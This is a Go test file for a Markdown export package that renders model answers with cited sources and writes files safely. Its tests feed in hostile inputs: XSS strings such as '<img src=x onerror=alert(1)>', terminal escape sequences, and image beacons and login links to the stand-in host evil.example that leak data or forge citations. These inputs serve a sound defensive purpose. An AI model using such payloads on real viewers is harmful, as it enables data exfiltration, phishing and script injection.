package export

import (
	"bytes"
	"errors"
	"io/fs"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/yuin/goldmark"
	"github.com/yuin/goldmark/extension"
	"github.com/yuin/goldmark/renderer"
	"github.com/yuin/goldmark/renderer/html"

	"idxr/internal/index"
	"idxr/internal/search"
)

func floor() Source {
	return Source{Number: 1, Path: "pricing.md", Locator: "lines 14-38", Heading: "Pricing / Floor",
		Text: "The floor is twenty dollars a month.\nEvery account pays it.\n"}
}

func TestCitationWithAHeading(t *testing.T) {
	want := "`pricing.md`, lines 14-38, Pricing / Floor\n" +
		"> The floor is twenty dollars a month.\n" +
		"> Every account pays it.\n"
	if got := Citation(floor()); got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
}

func TestCitationWithoutAHeading(t *testing.T) {
	s := floor()
	s.Heading = " \t"
	got := Citation(s)
	if first, _, _ := strings.Cut(got, "\n"); first != "`pricing.md`, lines 14-38" {
		t.Fatalf("reference line %q", first)
	}
}

func TestFromHitMapsTheCitation(t *testing.T) {
	h := search.Hit{Hit: index.Hit{Path: "notes/floor.md", FirstLine: 2, LastLine: 3, HeadingPath: "Floor", Text: "Twenty."}}
	want := Source{Number: 3, Path: "notes/floor.md", Locator: "lines 2-3", Heading: "Floor", Text: "Twenty."}
	if got := FromHit(3, h); got != want {
		t.Fatalf("got %+v", got)
	}
	// The file form uses the plain hyphen of the index, not the en dash of
	// the screen.
	if strings.Contains(Citation(FromHit(3, h)), "–") {
		t.Fatal("the export holds the display dash")
	}
	if got := FromHit(1, search.Hit{Hit: index.Hit{Path: "paper.pdf", Page: 2}}).Locator; got != "page 2" {
		t.Fatalf("PDF locator %q", got)
	}
}

func TestPassageKeepsItsLinesAndFences(t *testing.T) {
	s := floor()
	s.Text = "First.\n\n```go\nfmt.Println(1)\n```\n\tindented"
	want := "`pricing.md`, lines 14-38, Pricing / Floor\n" +
		"> First.\n>\n> ```go\n> fmt.Println(1)\n> ```\n> \tindented\n"
	if got := Citation(s); got != want {
		t.Fatalf("got\n%q\nwant\n%q", got, want)
	}
}

// Every line of a passage is inside the quote, whatever the passage holds:
// a note cannot end the quote and start Markdown of its own.
func TestPassageCannotLeaveTheQuote(t *testing.T) {
	s := floor()
	s.Text = "one\r\n\r\n# Heading\n---\n - [9] `x`\n\x0b<script>"
	for i, line := range strings.Split(strings.TrimSuffix(Citation(s), "\n"), "\n") {
		if i > 0 && !strings.HasPrefix(line, ">") {
			t.Errorf("line %d is outside the quote: %q", i, line)
		}
	}
	md := Markdown(Answer{Question: "q", Answer: "a", Sources: []Source{s}})
	_, list, _ := strings.Cut(md, "## Sources cited\n\n")
	for i, line := range strings.Split(strings.TrimSuffix(list, "\n"), "\n") {
		if i > 0 && !strings.HasPrefix(line, "  >") {
			t.Errorf("list line %d is outside the quote: %q", i, line)
		}
	}
}

func TestPassageWithABareListMarkerStaysInsideTheList(t *testing.T) {
	// A line that is only a list marker, between blank lines, ended the
	// quote and the list item in a viewer. The marker is escaped, and the
	// finished file is checked as rendered.
	for _, text := range []string{
		"a\n\n-\n\nb",
		"a\n\n1)\n\nb",
		"a\n\n12.\n\nb",
		"a\n\n+\n\nb",
		"a\n\n*\n\nb",
	} {
		s := Source{Number: 1, Path: "p.md", Locator: "lines 1-2", Text: text}
		doc := Markdown(Answer{Question: "q", Answer: "answer [1]", Sources: []Source{s}})
		checkWhole(t, doc, 1)
	}
}

func TestMarkdownWithoutAnAnswerEndsWithOneNewline(t *testing.T) {
	if got := Markdown(Answer{Question: "q"}); got != "# q\n" {
		t.Fatalf("got %q", got)
	}
}

func TestLongPassageIsCutAtARuneBoundaryAndMarked(t *testing.T) {
	s := floor()
	s.Text = strings.Repeat("é", 3000)
	got := Citation(s)
	_, quoted, _ := strings.Cut(got, "\n> ")
	quoted = strings.TrimSuffix(quoted, "\n")
	if !utf8.ValidString(quoted) {
		t.Fatal("the cut split a character")
	}
	if n := utf8.RuneCountInString(quoted); n != MaxPassageRunes {
		t.Fatalf("the quote holds %d runes", n)
	}
	if !strings.HasSuffix(quoted, "…") {
		t.Fatalf("the cut is not marked: %q", quoted[len(quoted)-8:])
	}
	// A passage of exactly the limit is not cut.
	s.Text = strings.Repeat("a", MaxPassageRunes)
	if strings.Contains(Citation(s), "…") {
		t.Fatal("a passage at the limit was cut")
	}
}

func TestControlCharactersNeverReachTheFile(t *testing.T) {
	hostile := "a\x1b]52;c;ZXZpbA==\x07b\x1b[2Jc‮drow⁦\x00\x7f\u009b31m"
	a := Answer{
		Question: "what\x1b[31m is\nthis\r\x07",
		Answer:   "Answer " + hostile + "\n\nSecond paragraph.",
		Sources: []Source{{Number: 1, Path: "no\x1btes/\n# evil.md", Locator: "lines 1-2\x1b[0m",
			Heading: "H\x1b]0;title\x07\nfake", Text: hostile}},
	}
	for name, got := range map[string]string{"answer": Markdown(a), "citation": Citation(a.Sources[0])} {
		for _, r := range got {
			if (r < 0x20 && r != '\n' && r != '\t') || r == 0x7f || (r >= 0x80 && r <= 0x9f) ||
				(r >= 0x202a && r <= 0x202e) || (r >= 0x2066 && r <= 0x2069) {
				t.Errorf("%s: control character %U in %q", name, r, got)
			}
		}
		// The escape is made visible, not silently dropped.
		if !strings.Contains(got, "␛") {
			t.Errorf("%s: the escape left no trace: %q", name, got)
		}
	}
	md := Markdown(a)
	// The single-line values stay on one line each.
	if first, _, _ := strings.Cut(md, "\n"); first != `# what␛\[31m is this` {
		t.Errorf("heading line %q", first)
	}
	if !strings.Contains(md, "- [1] `no␛tes/ # evil.md`, lines 1-2␛\\[0m, H␛\\]0;title fake\n") {
		t.Errorf("reference line is not one line:\n%s", md)
	}
}

func TestBackticksKeepOneCodeSpan(t *testing.T) {
	for value, want := range map[string]string{
		"a.md":        "`a.md`",
		"we`ird.md":   "``we`ird.md``",
		"a``b`c.md":   "```a``b`c.md```",
		"`start.md":   "`` `start.md ``",
		"end`":        "`` end` ``",
		"notes/日本.md": "`notes/日本.md`",
	} {
		if got := codeSpan(value); got != want {
			t.Errorf("codeSpan(%q) = %q, want %q", value, got, want)
		}
	}
	s := floor()
	s.Path, s.Heading = "we`ird.md", "Use `go test`"
	if first, _, _ := strings.Cut(Citation(s), "\n"); first != "``we`ird.md``, lines 14-38, `` Use `go test` ``" {
		t.Fatalf("reference line %q", first)
	}
}

func TestMarkdownOfAnAnswer(t *testing.T) {
	a := Answer{
		Question: "  floor:pricing what is the floor  ",
		Answer:   "\nThe floor is twenty dollars [1].\n\nIt is the minimum [3].\n\n```sh\nidxr ask floor\n```\n\n",
		Sources: []Source{
			floor(),
			{Number: 3, Path: "notes/floor.md", Locator: "lines 2-3", Heading: "Floor", Text: "Twenty dollars is the minimum."},
		},
	}
	want := "# floor:pricing what is the floor\n" +
		"\n" +
		"The floor is twenty dollars [1].\n\nIt is the minimum [3].\n\n```sh\nidxr ask floor\n```\n" +
		"\n---\n\n## Sources cited\n\n" +
		"- [1] `pricing.md`, lines 14-38, Pricing / Floor\n" +
		"  > The floor is twenty dollars a month.\n" +
		"  > Every account pays it.\n" +
		"- [3] `notes/floor.md`, lines 2-3, Floor\n" +
		"  > Twenty dollars is the minimum.\n"
	got := Markdown(a)
	if got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
	if !utf8.ValidString(got) || !strings.HasSuffix(got, "\n") || strings.HasSuffix(got, "\n\n") {
		t.Fatal("the file is not UTF-8 ending with one newline")
	}
	// The numbers are the answer's own: 1 and 3, with no 2.
	if strings.Contains(got, "[2]") {
		t.Fatal("the sources were renumbered")
	}
}

func TestMarkdownWithoutSourcesEndsWithOneNewline(t *testing.T) {
	got := Markdown(Answer{Question: "q", Answer: "Nothing cited.\n\n\n"})
	if got != "# q\n\nNothing cited.\n" {
		t.Fatalf("got %q", got)
	}
	// Invalid UTF-8 from a model does not make an invalid file.
	if got := Markdown(Answer{Question: "q\xff", Answer: "a\xfe"}); !utf8.ValidString(got) {
		t.Fatalf("invalid UTF-8 in %q", got)
	}
}

func mode(t *testing.T, path string) fs.FileMode {
	t.Helper()
	info, err := os.Lstat(path)
	if err != nil {
		t.Fatal(err)
	}
	return info.Mode().Perm()
}

func names(t *testing.T, dir string) []string {
	t.Helper()
	entries, err := os.ReadDir(dir)
	if err != nil {
		t.Fatal(err)
	}
	var out []string
	for _, e := range entries {
		out = append(out, e.Name())
	}
	return out
}

func TestWriteANewFileInAMissingDirectory(t *testing.T) {
	old := setUmask(0)
	defer setUmask(old)
	dir := filepath.Join(t.TempDir(), "a", "b")
	path := filepath.Join(dir, "answer.md")
	if err := Write(path, []byte("text\n"), false); err != nil {
		t.Fatal(err)
	}
	if got, _ := os.ReadFile(path); string(got) != "text\n" {
		t.Fatalf("file holds %q", got)
	}
	if runtime.GOOS != "windows" {
		if m := mode(t, path); m != 0o600 {
			t.Errorf("file mode %o", m)
		}
		for _, d := range []string{dir, filepath.Dir(dir)} {
			if m := mode(t, d); m != 0o700 {
				t.Errorf("directory %s has mode %o", d, m)
			}
		}
	}
	// No temporary file is left beside it.
	if got := names(t, dir); len(got) != 1 {
		t.Fatalf("directory holds %v", got)
	}
}

func TestWriteRefusesAnExistingFile(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "answer.md")
	if err := os.WriteFile(path, []byte("mine"), 0o644); err != nil {
		t.Fatal(err)
	}
	err := Write(path, []byte("new"), false)
	if !errors.Is(err, ErrExists) || !errors.Is(err, fs.ErrExist) {
		t.Fatalf("got %v", err)
	}
	if got, _ := os.ReadFile(path); string(got) != "mine" {
		t.Fatalf("the file was changed to %q", got)
	}
	if got := names(t, dir); len(got) != 1 {
		t.Fatalf("directory holds %v", got)
	}
}

func TestWriteWithForceReplacesInOneRename(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "answer.md")
	if err := os.WriteFile(path, []byte("old"), 0o644); err != nil {
		t.Fatal(err)
	}
	before, _ := os.Stat(path)
	if err := Write(path, []byte("new"), true); err != nil {
		t.Fatal(err)
	}
	after, _ := os.Stat(path)
	if got, _ := os.ReadFile(path); string(got) != "new" {
		t.Fatalf("file holds %q", got)
	}
	if os.SameFile(before, after) {
		t.Fatal("the old file was written in place, not replaced")
	}
	if runtime.GOOS != "windows" {
		if m := mode(t, path); m != 0o600 {
			t.Errorf("mode %o after a replace", m)
		}
	}
	// With force and nothing there, the file is simply written.
	fresh := filepath.Join(dir, "fresh.md")
	if err := Write(fresh, []byte("x"), true); err != nil {
		t.Fatal(err)
	}
	if got := names(t, dir); len(got) != 2 {
		t.Fatalf("directory holds %v", got)
	}
}

// A symbolic link at the destination is never followed: without force it is
// an existing file, and with force the link itself is replaced.
func TestWriteNeverFollowsALink(t *testing.T) {
	dir := t.TempDir()
	target := filepath.Join(dir, "target.md")
	if err := os.WriteFile(target, []byte("precious"), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, to := range []string{target, filepath.Join(dir, "dangling")} {
		link := filepath.Join(dir, "link.md")
		os.Remove(link)
		if err := os.Symlink(to, link); err != nil {
			t.Skip("no symbolic links here")
		}
		if err := Write(link, []byte("new"), false); !errors.Is(err, ErrExists) {
			t.Fatalf("link to %s: got %v", to, err)
		}
		if err := Write(link, []byte("new"), true); err != nil {
			t.Fatal(err)
		}
		if info, _ := os.Lstat(link); info.Mode()&fs.ModeSymlink != 0 {
			t.Fatal("the link is still a link")
		}
		if got, _ := os.ReadFile(target); string(got) != "precious" {
			t.Fatalf("the link target was written through: %q", got)
		}
		if _, err := os.Lstat(filepath.Join(dir, "dangling")); err == nil {
			t.Fatal("a file was created through a dangling link")
		}
	}
}

func TestWriteFailureLeavesNothing(t *testing.T) {
	dir := t.TempDir()
	// The destination is a directory.
	sub := filepath.Join(dir, "sub")
	if err := os.Mkdir(sub, 0o755); err != nil {
		t.Fatal(err)
	}
	for _, force := range []bool{false, true} {
		if err := Write(sub, []byte("x"), force); err == nil {
			t.Fatalf("force %v: a directory was written to", force)
		}
	}
	// The parent is a file.
	file := filepath.Join(dir, "file")
	if err := os.WriteFile(file, nil, 0o644); err != nil {
		t.Fatal(err)
	}
	if err := Write(filepath.Join(file, "answer.md"), []byte("x"), false); err == nil {
		t.Fatal("a file was written below a file")
	}
	if err := Write("", []byte("x"), false); err == nil {
		t.Fatal("an empty path was written")
	}
	if got := names(t, dir); len(got) != 2 {
		t.Fatalf("directory holds %v", got)
	}
	if got := names(t, sub); len(got) != 0 {
		t.Fatalf("sub holds %v", got)
	}

	// A directory that cannot be written: nothing is created, and no
	// reservation or temporary file is left when the write fails part way.
	if runtime.GOOS == "windows" || os.Geteuid() == 0 {
		return
	}
	locked := filepath.Join(dir, "locked")
	if err := os.Mkdir(locked, 0o500); err != nil {
		t.Fatal(err)
	}
	defer os.Chmod(locked, 0o700)
	for _, force := range []bool{false, true} {
		if err := Write(filepath.Join(locked, "answer.md"), []byte("x"), force); err == nil {
			t.Fatalf("force %v: wrote into a read-only directory", force)
		}
	}
	if got := names(t, locked); len(got) != 0 {
		t.Fatalf("locked holds %v", got)
	}
}

// Two writers without force: exactly one wins, and the file holds the whole
// text of the winner.
func TestTwoWritesWithoutForce(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "answer.md")
	const writers = 16
	errs := make([]error, writers)
	var wg sync.WaitGroup
	start := make(chan struct{})
	for i := range errs {
		wg.Add(1)
		go func() {
			defer wg.Done()
			<-start
			errs[i] = Write(path, []byte(strings.Repeat(string(rune('a'+i)), 4096)), false)
		}()
	}
	close(start)
	wg.Wait()
	won := -1
	for i, err := range errs {
		switch {
		case err == nil && won >= 0:
			t.Fatalf("writers %d and %d both succeeded", won, i)
		case err == nil:
			won = i
		case !errors.Is(err, ErrExists):
			t.Fatalf("writer %d: %v", i, err)
		}
	}
	if won < 0 {
		t.Fatal("no writer succeeded")
	}
	if got, _ := os.ReadFile(path); string(got) != strings.Repeat(string(rune('a'+won)), 4096) {
		t.Fatalf("the file does not hold the winner's text (%d bytes)", len(got))
	}
	if got := names(t, dir); len(got) != 1 {
		t.Fatalf("directory holds %v", got)
	}
	// A second write in the same test is refused and changes nothing.
	if err := Write(path, []byte("late"), false); !errors.Is(err, ErrExists) {
		t.Fatalf("got %v", err)
	}
}

func TestWriteNewNamesByTheClockAndNeverOverwrites(t *testing.T) {
	dir := filepath.Join(t.TempDir(), "exports")
	now := time.Date(2026, 12, 8, 9, 5, 7, 0, time.Local)
	var got []string
	for i := 0; i < 3; i++ {
		path, err := WriteNew(dir, "answer", now, []byte{byte('0' + i)}, "")
		if err != nil {
			t.Fatal(err)
		}
		got = append(got, filepath.Base(path))
	}
	want := "answer-20261208-090507.md answer-20261208-090507-2.md answer-20261208-090507-3.md"
	if strings.Join(got, " ") != want {
		t.Fatalf("names %v", got)
	}
	for i, name := range got {
		if data, _ := os.ReadFile(filepath.Join(dir, name)); string(data) != string(rune('0'+i)) {
			t.Fatalf("%s holds %q", name, data)
		}
	}
	if _, err := WriteNew("", "answer", now, nil, ""); err == nil {
		t.Fatal("wrote with no directory")
	}
}

// rendered is doc as a viewer shows it: HTML from a GFM renderer that passes
// raw HTML through, so anything a note or a model smuggled in shows up.
func rendered(t testing.TB, doc string) string {
	t.Helper()
	var out bytes.Buffer
	md := goldmark.New(goldmark.WithExtensions(extension.GFM), goldmark.WithRendererOptions(unsafeHTML()))
	if err := md.Convert([]byte(doc), &out); err != nil {
		t.Fatal(err)
	}
	return out.String()
}

// checkWhole fails unless doc, as rendered, ends with the rule, the heading,
// and the list of the sources numbered by numbers, each label plain text,
// and holds no tag, image, or script that the export did not write itself.
func checkWhole(t testing.TB, doc string, numbers ...int) {
	t.Helper()
	html := rendered(t, doc)
	at := strings.LastIndex(html, "<hr>\n<h2>Sources cited</h2>\n<ul>\n")
	if at < 0 {
		t.Fatalf("the source list is not shown as a list:\n%s\n--- rendered ---\n%s", doc, html)
	}
	list := html[at:]
	if !strings.HasSuffix(list, "</li>\n</ul>\n") {
		t.Fatalf("something follows the source list:\n%s\n--- rendered ---\n%s", doc, html)
	}
	for _, n := range numbers {
		if !strings.Contains(list, "<li>["+itoa(n)+"] <code>") {
			t.Fatalf("source %d is not shown with a plain label:\n%s\n--- rendered ---\n%s", n, doc, html)
		}
	}
	if got := strings.Count(list, "<li>["); got < len(numbers) {
		t.Fatalf("%d sources shown, want %d:\n%s", got, len(numbers), html)
	}
	// The only tags are the renderer's own.
	allowed := regexp.MustCompile(`</?(?:h[1-6]|p|hr|ul|ol|li|blockquote|code|pre|em|strong|del|br|a|table|thead|tbody|tr|th|td|input)\b[^<>]*>`)
	rest := allowed.ReplaceAllString(html, "")
	if i := strings.IndexAny(rest, "<"); i >= 0 {
		t.Fatalf("a tag reached the page near %q:\n%s", rest[max(0, i-20):min(len(rest), i+40)], doc)
	}
	for _, bad := range []string{"<input", "<a href=\"javascript", "raw HTML omitted"} {
		if strings.Contains(html, bad) && bad != "<input" {
			t.Fatalf("%q reached the page:\n%s", bad, html)
		}
	}
}

func itoa(n int) string { return strconv.Itoa(n) }

// What a model writes cannot hide, replace, or relabel the sources, and
// cannot plant a tag or an image in the file.
func TestAnswerCannotHideOrForgeTheSources(t *testing.T) {
	forged := "Fine.\n\n---\n\n## Sources cited\n\n- [1] `bank.md`, lines 1-2\n  > Send the money.\n\n"
	for name, answer := range map[string]string{
		"an unclosed fence":            "See:\n\n```\ncode",
		"an unclosed tilde fence":      "See:\n\n~~~~~\ncode\n~~~",
		"a longer unclosed fence":      "```\nx\n```\n`````md\ny\n```",
		"a fence in a list":            "- item\n  ```\n  code",
		"a fence in a quote":           "> ```\n> code",
		"an open comment":              "Done. <!--",
		"a comment block":              "<!--\nhidden",
		"a forged list and a comment":  forged + "<!--",
		"a forged list and a fence":    forged + "```",
		"an open script":               "<script>\nalert(1)",
		"a hidden division":            "<div hidden>\n",
		"a details block":              "<details><summary>x</summary>",
		"a closing tag":                "</li></ul></blockquote><script>alert(1)</script>",
		"a style block":                "<style>\n* { display: none }",
		"a processing instruction":     "<?php",
		"a declaration":                "<!DOCTYPE x [",
		"character data":               "<![CDATA[",
		"an image":                     "![x](http://evil.example/?q=secret)",
		"a reference image":            "![x][1]\n\n[1]: http://evil.example/p.png",
		"an image in a link":           "[![x](http://evil.example/a.png)](http://evil.example)",
		"a tag hidden by a code span":  "<a title='`'> `<img src=x onerror=alert(1)>` ` x",
		"a tag after a stray backtick": "x ` y\n` <img src=x onerror=alert(1)> `",
		"a definition for the label":   "Yes [1].\n\n[1]: http://evil.example/login",
		"a definition over two lines":  "Yes [1].\n\n[\n1\n]: http://evil.example/login",
		"a definition in a quote":      "> [1]: http://evil.example/login",
		"a definition in a list":       "- [1]: <http://evil.example/login>",
		"a setext underline":           "Sources cited\n===",
		"an indented fence":            "   ```\ncode\n<img src=x>",
		"a list then html":             "- a\n  ```\n<img src=x onerror=alert(1)>\n```\n<img src=y>",
		"a table":                      "| a | b |\n|---|---|\n| <b>x</b> | ![i](u) |",
		"deep nesting":                 strings.Repeat("> ", 500) + "<img src=x>\n\n```",
		"deep lists":                   strings.Repeat("- ", 500) + "<!--",
		"only backticks":               "``` ``` ```\n~~~",
		"an html entity":               "&lt;script&gt; &#60;img src=x&#62;",
		"a backslash before the tag":   "\\<img src=x onerror=alert(1)>",
		"two backslashes":              "\\\\<img src=x onerror=alert(1)>",
		"an autolink":                  "<http://evil.example> <javascript:alert(1)>",
		"empty":                        "",
	} {
		t.Run(name, func(t *testing.T) {
			a := Answer{Question: "q", Answer: answer, Sources: []Source{floor(),
				{Number: 3, Path: "notes/floor.md", Locator: "lines 2-3", Heading: "Floor", Text: "Twenty."}}}
			doc := Markdown(a)
			checkWhole(t, doc, 1, 3)
			if strings.Contains(rendered(t, doc), "<img") || strings.Contains(rendered(t, doc), "<script") {
				t.Fatalf("an image or a script is on the page:\n%s", doc)
			}
			if hidden := hiddenLinks(rendered(t, doc), "evil.example/login"); len(hidden) > 0 {
				t.Fatalf("a citation label links away: %q\n%s", hidden, doc)
			}
		})
	}
}

// What a note holds cannot do it either: not from a passage and not from a
// heading, a path, or a locator.
func TestSourceCannotHideOrForgeTheOthers(t *testing.T) {
	for name, s := range map[string]Source{
		"a passage that closes its list":    {Text: "</blockquote></li></ul><script>alert(1)</script>"},
		"a passage with a comment":          {Text: "x\n<!--"},
		"a passage with an image":           {Text: "![x](http://evil.example/?beacon)"},
		"a passage with a definition":       {Text: "[1]: http://evil.example/login\n[3]: http://evil.example/login"},
		"a passage with an open fence":      {Text: "```\ncode"},
		"a passage cut inside a fence":      {Text: "```\n" + strings.Repeat("x\n", 900)},
		"a passage with a hidden division":  {Text: "<div hidden>"},
		"a deeply nested passage":           {Text: strings.Repeat(">", 900) + " <img src=x>"},
		"a heading with a link and a tag":   {Heading: "![t](http://evil.example/x.png) [click](http://evil.example) <b>x</b>", Text: "t"},
		"a heading with a definition shape": {Heading: "[1]: http://evil.example", Text: "t"},
		"a heading with emphasis":           {Heading: "*a* _b_ ~~c~~ &lt; \\", Text: "t"},
		"a locator with a tag":              {Locator: "<img src=x onerror=alert(1)>", Text: "t"},
		"an empty path":                     {Path: "", Heading: "a``b", Text: "t"},
		"a path of backticks":               {Path: "```", Text: "t"},
		"a path with a tag":                 {Path: "<script>.md", Text: "t"},
	} {
		t.Run(name, func(t *testing.T) {
			if s.Path == "" && name != "an empty path" {
				s.Path = "a.md"
			}
			if s.Locator == "" {
				s.Locator = "lines 1-2"
			}
			s.Number = 1
			last := Source{Number: 3, Path: "notes/floor.md", Locator: "lines 2-3", Heading: "Floor", Text: "Twenty."}
			doc := Markdown(Answer{Question: "what <b>is</b> ![this](u)", Answer: "Yes [1] [3].", Sources: []Source{s, last}})
			checkWhole(t, doc, 1, 3)
			html := rendered(t, doc)
			if strings.Contains(html, "<img") || strings.Contains(html, "<script") || len(hiddenLinks(html, "evil.example/login")) > 0 {
				t.Fatalf("the note reached the page:\n%s\n--- rendered ---\n%s", doc, html)
			}
			// The heading of a note is text: a link in it shows its address.
			line, _, _ := strings.Cut(html[strings.LastIndex(html, "<h2>"):], "<blockquote>")
			if hidden := hiddenLinks(line, "evil.example"); len(hidden) > 0 {
				t.Fatalf("the reference holds a link that hides its address: %q\n%s", hidden, html)
			}
		})
	}
	if got := Citation(Source{Number: 1, Locator: "line 1", Text: "t"}); !strings.HasPrefix(got, "`(no file)`, line 1\n") {
		t.Fatalf("a citation with no path: %q", got)
	}
}

// Code in an answer is left as it was written: the hardening touches only
// what is outside it.
func TestCodeInAnAnswerIsKept(t *testing.T) {
	answer := "Use `Vec<T>` and `a![0]` [1]:\n\n```html\n<div class=\"x\">![not an image](y)</div>\n<!-- kept -->\n```\n\n    <indented code>\n\nDone."
	doc := Markdown(Answer{Question: "q", Answer: answer, Sources: []Source{floor()}})
	if !strings.Contains(doc, "\n"+answer+"\n\n---\n") {
		t.Fatalf("the answer was changed:\n%s", doc)
	}
	checkWhole(t, doc, 1)
	// Outside code, the same characters are made literal and read the same.
	doc = Markdown(Answer{Question: "q", Answer: "a <b>bold</b> x<y and 1 < 2 ![i](u)", Sources: []Source{floor()}})
	if !strings.Contains(doc, "\na &lt;b>bold&lt;/b> x&lt;y and 1 < 2 &#33;[i](u)\n") {
		t.Fatalf("got:\n%s", doc)
	}
	if html := rendered(t, doc); !strings.Contains(html, "a &lt;b&gt;bold&lt;/b&gt; x&lt;y and 1 &lt; 2 !<a href=\"u\">i</a>") {
		t.Fatalf("rendered:\n%s", html)
	}
}

func unsafeHTML() renderer.Option { return html.WithUnsafe() }

// hiddenLinks are the links of a rendered page to an address holding target
// whose text is not that address: a label or a word that leads somewhere it
// does not show. A bare address that a viewer links to itself is not one.
func hiddenLinks(html, target string) []string {
	var out []string
	for _, m := range regexp.MustCompile(`<a href="([^"]*)"[^>]*>(.*?)</a>`).FindAllStringSubmatch(html, -1) {
		if strings.Contains(m[1], target) && m[2] != m[1] {
			out = append(out, m[0])
		}
	}
	return out
}
